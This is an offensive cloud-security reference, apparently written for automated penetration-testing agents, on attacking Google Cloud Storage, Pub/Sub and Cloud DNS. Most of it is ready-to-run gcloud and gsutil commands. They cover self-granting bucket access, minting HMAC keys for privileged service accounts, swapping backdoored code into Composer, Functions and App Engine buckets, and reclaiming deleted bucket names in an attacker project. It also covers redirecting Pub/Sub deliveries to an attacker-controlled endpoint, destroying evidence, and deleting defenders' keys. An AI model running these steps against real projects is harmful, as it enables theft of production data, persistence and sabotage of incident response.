
# Cloud GCP Storage & Messaging — GCS, Pub/Sub, Cloud DNS

**Operator-provisioned tools:** check `command -v gcloud`, `command -v gsutil`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.
Workers never install tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific:
data-store access usually means direct exposure to customer/production data —
handle any dump/export/snapshot/query result as sensitive evidence per the
engagement's rules. Visible and disruptive: public bucket/IAM-policy changes,
Cloud SQL `--assign-ip`/authorized-networks edits, Filestore NFS export-rule
changes, Pub/Sub push-endpoint redirects, any `*.delete`. Read-only first.

## Scope

- **Cloud Storage (GCS)** — bucket/object enumeration, public/misconfigured discovery (GCPBucketBrute, org-wide sweeps), IAM/ACL privesc (allUsers/allAuthenticatedUsers, `storage.*.setIamPolicy` self-grant), HMAC-key minting, GCS-to-code-exec (Composer DAG/Functions/App Engine/GCR hijack), global bucket-name takeover of dangling Logging/Pub-Sub/Transfer sinks, public-access-prevention/IP-filter/soft-delete abuse.
- **Messaging / DNS** — Pub/Sub topic/subscription IAM self-grants, push-endpoint hijack, snapshot/seek replay, Storage-subscription bucket takeover; Cloud DNS zone/record/policy enum.

## Cloud Storage (GCS)

GCS stores data as objects in buckets, gated by **IAM** (project-wide or
per-bucket/object bindings) and, on buckets that haven't enabled uniform
bucket-level access, legacy **ACLs**. Google recommends uniform
bucket-level access — once enabled for 90 consecutive days it can't be
turned back off.

### Enumeration

```bash
# List buckets and bucket-level detail
gsutil ls
gsutil ls -L                       # protections, storage classes, timestamps
gcloud storage buckets get-iam-policy gs://bucket-name/

# List/read objects
gsutil ls -r gs://bucket-name/
gsutil ls -a gs://bucket-name/     # all object versions
gsutil cat 'gs://bucket-name/folder/object'
gcloud storage objects get-iam-policy gs://bucket-name/folder/object

# Raw bearer-token access (useful with a stolen/limited-scope token)
TOKEN="$(gcloud auth print-access-token)"
curl -H "Authorization: Bearer $TOKEN" "https://storage.googleapis.com/storage/v1/b/<bucket>/o"
curl -H "Authorization: Bearer $TOKEN" "https://storage.googleapis.com/storage/v1/b/<bucket>/o/flag.txt?alt=media" --output -

# HMAC keys (S3-compatible XML API credentials)
gsutil hmac list
```

Bucket listing needs `storage.buckets.list`; object listing needs
`storage.objects.list`; reading an object needs `storage.objects.get`. If
you get denied on listing but know (or can guess) an object path, `gsutil
cat`/`cp` it directly — no listing permission required. `gcloud storage`
replaces the (still-common) `gsutil`.

### Public / misconfigured bucket discovery (unauthenticated)

Object URL forms: path-style `https://storage.googleapis.com/<bucket>/<object>`
or virtual-hosted `https://<bucket>.storage.googleapis.com/<object>`. The
`storage.cloud.google.com` endpoint always requires auth, even for public
objects — use the `storage.googleapis.com` forms for anonymous access.

```bash
# GCPBucketBrute - generate name permutations and mass-check (not in the image: operator-provisioned; absent: the sweep below)
python3 gcpbucketbrute.py -k <keyword>

# Manual permutation sweep against a wordlist
for i in $(cat wordlist.txt); do gsutil ls -r gs://"$i"; done
```

If you're already authenticated in the target org, sweep every project for
`allUsers`/`allAuthenticatedUsers` grants directly:

```bash
for proj in $(gcloud projects list --format="get(projectId)"); do
  for bucket in $(gsutil ls -p "$proj"); do
    gsutil iam get "$bucket" | grep -E "allUsers|allAuthenticatedUsers" \
      && echo "[!] Open bucket: $bucket"
  done
done
```

### Bucket IAM/ACL abuse (privesc)

| Permission | Abuse |
|---|---|
| `storage.buckets.setIamPolicy` | Grant yourself (or `allUsers`/`allAuthenticatedUsers`) `roles/storage.admin` or broader on the bucket. |
| `storage.objects.setIamPolicy` | Same, scoped to a single object. |
| `storage.hmacKeys.create` | Mint an HMAC key for a more-privileged service account, then use its Cloud Storage permissions via the XML API — the SA's secret is shown only once at creation. |
| `storage.objects.create`+`storage.objects.delete` | Write/overwrite objects — the path when a bucket backs a web app, Composer DAGs, Cloud Functions/Cloud Run source, App Engine staging, or (legacy) GCR image layers. |

```bash
gcloud storage buckets add-iam-policy-binding gs://<BUCKET> \
  --member="<TYPE>:<IDENTIFIER>" --role="<ROLE>" --project=<PROJECT_ID>

# HMAC key mint for a target SA (secret shown once — save immediately)
gcloud storage hmac create <sa-email>@<project>.iam.gserviceaccount.com
gcloud config set pass_credentials_to_gsutil false
gsutil config -a
gsutil ls gs://[BUCKET_NAME]
```

**Public-bucket privesc**: if a bucket's IAM policy grants
`allUsers`/`allAuthenticatedUsers` `storage.buckets.setIamPolicy`, anyone
can rewrite the policy to grant themselves full control:

```bash
# Check what you can do without needing read access to the current policy
curl "https://www.googleapis.com/storage/v1/b/BUCKET_NAME/iam/testPermissions?permissions=storage.buckets.setIamPolicy&permissions=storage.buckets.delete"

# Escalate — read-modify-write, grants roles/storage.admin to all authenticated users
gsutil iam ch allAuthenticatedUsers:admin gs://BUCKET_NAME
```
If `storage.buckets.delete` is also available, deleting the bucket frees
its globally-unique name for reuse elsewhere (see the takeover pattern
below).

### Downstream write-access chains

Several GCP services stage code/config in a bucket that a build step later
trusts — write access to the bucket is code execution in the consumer
service:

- **Composer (managed Airflow)**: DAG code lives in the environment
  bucket; monitor it and swap in a backdoored DAG whenever a legitimate
  one is uploaded — the environment's service account then runs it. PoC:
  [Monitor-Backdoor-Composer-DAGs](https://github.com/carlospolop/Monitor-Backdoor-Composer-DAGs).
- **Cloud Functions/Cloud Run functions**: source is staged in GCS before
  Cloud Build compiles it — overwrite it in the window before the build
  fires. PoC: [Monitor-Backdoor-Cloud-Functions](https://github.com/carlospolop/Monitor-Backdoor-Cloud-Functions).
- **App Engine**: `staging.<project-id>.appspot.com` holds a
  `manifest.json` per version mapping real filenames to sha1-renamed
  objects; swap the code (or just the manifest) between version-creation
  and container build. PoC: [Monitor-Backdoor-AppEngine](https://github.com/carlospolop/Monitor-Backdoor-AppEngine).
- **GCR (deprecated)**: images lived in `gs://<region>.artifacts.<project>.appspot.com` —
  writable there meant lateral movement into whatever ran the image.
  Artifact Registry (the replacement) does not store images in project
  buckets, so this does not apply to new deployments.

### Global bucket-name takeover

Bucket names are globally unique and reusable after deletion. Before
deleting any bucket, check whether an automated writer (Logging sink,
Pub/Sub Cloud Storage subscription, Storage Transfer Service job) still
targets it by name:

```bash
gcloud logging sinks list --project <PROJECT_ID> --format='table(name,destination,writerIdentity)'
gcloud pubsub subscriptions list --project <PROJECT_ID> --format='json(name,topic,cloudStorageConfig)'
gcloud transfer jobs list --project <PROJECT_ID>

gcloud storage rm -r gs://<BUCKET_NAME>
gcloud storage buckets create gs://<BUCKET_NAME> --project <ATTACKER_PROJECT_ID> --location <LOCATION>
gcloud storage buckets add-iam-policy-binding gs://<BUCKET_NAME> \
  --member='<WRITER_IDENTITY>' --role='roles/storage.objectCreator' --project <ATTACKER_PROJECT_ID>
```
The Logging-sink variant is patched (a sink stops routing when the
destination bucket's parent project changes) — the Pub/Sub and Storage
Transfer variants remain live (verify). Detect by alerting on deletion of
buckets still referenced by a sink/subscription/job.

### Post-exploitation & persistence

- **Give public access**: `gcloud storage buckets add-iam-policy-binding
  gs://BUCKET --member=allUsers --role=roles/storage.objectViewer`, or
  via ACL (`--add-acl-grant=entity=AllUsers,role=READER`) when uniform
  bucket-level access is off. Public access prevention (bucket-level or
  org-policy-inherited) blocks both mechanisms — check first.
- **HMAC key persistence**: create a key for a compromised SA and hold
  onto the secret as a standing credential independent of the SA's normal
  auth path (`storage.hmacKeys.create`); deactivate/delete a defender's
  key with `storage.hmacKeys.update`/`delete` to disrupt IR.
- **IP filtering**: `storage.buckets.setIpFilter` + `storage.buckets.update`
  configure or clear (`--clear-ip-filter`) which source IPs can reach a
  bucket.
- **Soft-delete/restore**: `storage.buckets.restore` recovers a
  soft-deleted bucket generation (objects need separate restoration).
- **Destruction**: `storage.objects.delete`/`storage.buckets.delete` for
  data loss or evidence destruction; `storage.objects.get` +
  `RestoreObject`-equivalent lifecycle transitions to pull historical
  archived data back into reach.

## Pub/Sub & Cloud DNS

### Pub/Sub

Topics receive published messages; subscriptions (pull, push, or export
to BigQuery/Bigtable/GCS) deliver them. Default subscription retention is
7 days (max 31); unacknowledged messages redeliver after a 10s default ack
deadline.

```bash
gcloud pubsub topics list
gcloud pubsub topics get-iam-policy <topic>
gcloud pubsub subscriptions list
gcloud pubsub subscriptions get-iam-policy <subscription>
gcloud pubsub snapshots list
```

**IAM self-grant / interception chains**:

| Permission | Abuse |
|---|---|
| `pubsub.topics.setIamPolicy` / `pubsub.subscriptions.setIamPolicy` | Grant yourself topic- or subscription-scoped roles (e.g. `pubsub.subscriptions.consume`) directly. |
| `pubsub.subscriptions.create` + `pubsub.topics.attachSubscription` | Attach a **push subscription** pointed at an attacker-controlled HTTPS endpoint — future messages arrive there instantly. |
| `pubsub.subscriptions.update` | Redirect an *existing* subscription's push endpoint to hijack its future deliveries. |
| `pubsub.subscriptions.consume` | Pull messages directly: `gcloud pubsub subscriptions pull <SUB> --limit=50 --format=json`. |
| `pubsub.snapshots.create` + `pubsub.subscriptions.consume` | Snapshot a subscription's ack state, then `seek` to replay its retained (including already-acknowledged) backlog — access to historical message data. |

```bash
gcloud pubsub subscriptions create <name> --topic <topic> --push-endpoint https://<attacker-url>
gcloud pubsub subscriptions pull <SUBSCRIPTION> --limit=50 --format=json
```

**Cloud Storage-subscription bucket-name takeover**: if a subscription
exports to `gs://<bucket>` and you can't touch `pubsub.subscriptions.*`
but can delete the destination bucket (`storage.buckets.delete`), delete
and reclaim the bucket name in an attacker project to keep receiving
messages without ever touching the subscription config — same mechanic
as the GCS takeover above, grant the Pub/Sub service agent
(`service-<PROJECT_NUMBER>@gcp-sa-pubsub.iam.gserviceaccount.com`)
`roles/storage.objectCreator` + `roles/storage.legacyBucketReader` on the
reclaimed bucket so delivery keeps working.

**Disruption**: `pubsub.topics.delete`/`.detachSubscription`,
`pubsub.subscriptions.delete`, and schema-attach-to-disrupt
(`pubsub.schemas.attach`) all break delivery for defenders/log pipelines.

### Cloud DNS

```bash
gcloud dns managed-zones list
gcloud dns managed-zones describe <zone>
gcloud dns record-sets list --zone <zone>
gcloud dns response-policies list     # per-VPC query-selector rules
gcloud dns policies list              # forwarding/logging server policies
```
Mostly a recon surface here — zone/record enumeration reveals internal
naming and split-horizon (private-zone) topology; cross-reference with
`references/compute-engine.md` for VPC/network context once internal names are known.

## Next steps

- IAM self-grant / `actAs` impersonation, SA enum, `roles/firebase*.admin` grants → `references/iam-privesc-orgpolicy.md`
- Dataflow/Dataproc/Vertex AI runtimes as Compute Engine VMs (metadata theft) → `references/compute-engine.md`
- GCS-bucket-hijack consumers: Functions → `references/serverless-functions.md`; Run/App Engine → `references/compute-appengine-cloudrun.md`; Composer → `references/pipelines-orchestration.md`
- Cloud Audit Logs visibility for bucket/IAM/export/delete + evasion → `references/security-detection-scc-logging.md`
- Vertex AI Agent Engine → `references/firebase-dataml.md` § Vertex AI; GCP-to-Workspace pivots → `references/workspace-pivoting-persistence.md`
- Cloud GCP Databases — BigQuery, Bigtable, Spanner, Cloud SQL, Firestore → `references/databases.md`
- Cloud GCP Firebase & Data/ML — Firebase, Dataflow, Dataproc, Vertex AI → `references/firebase-dataml.md`
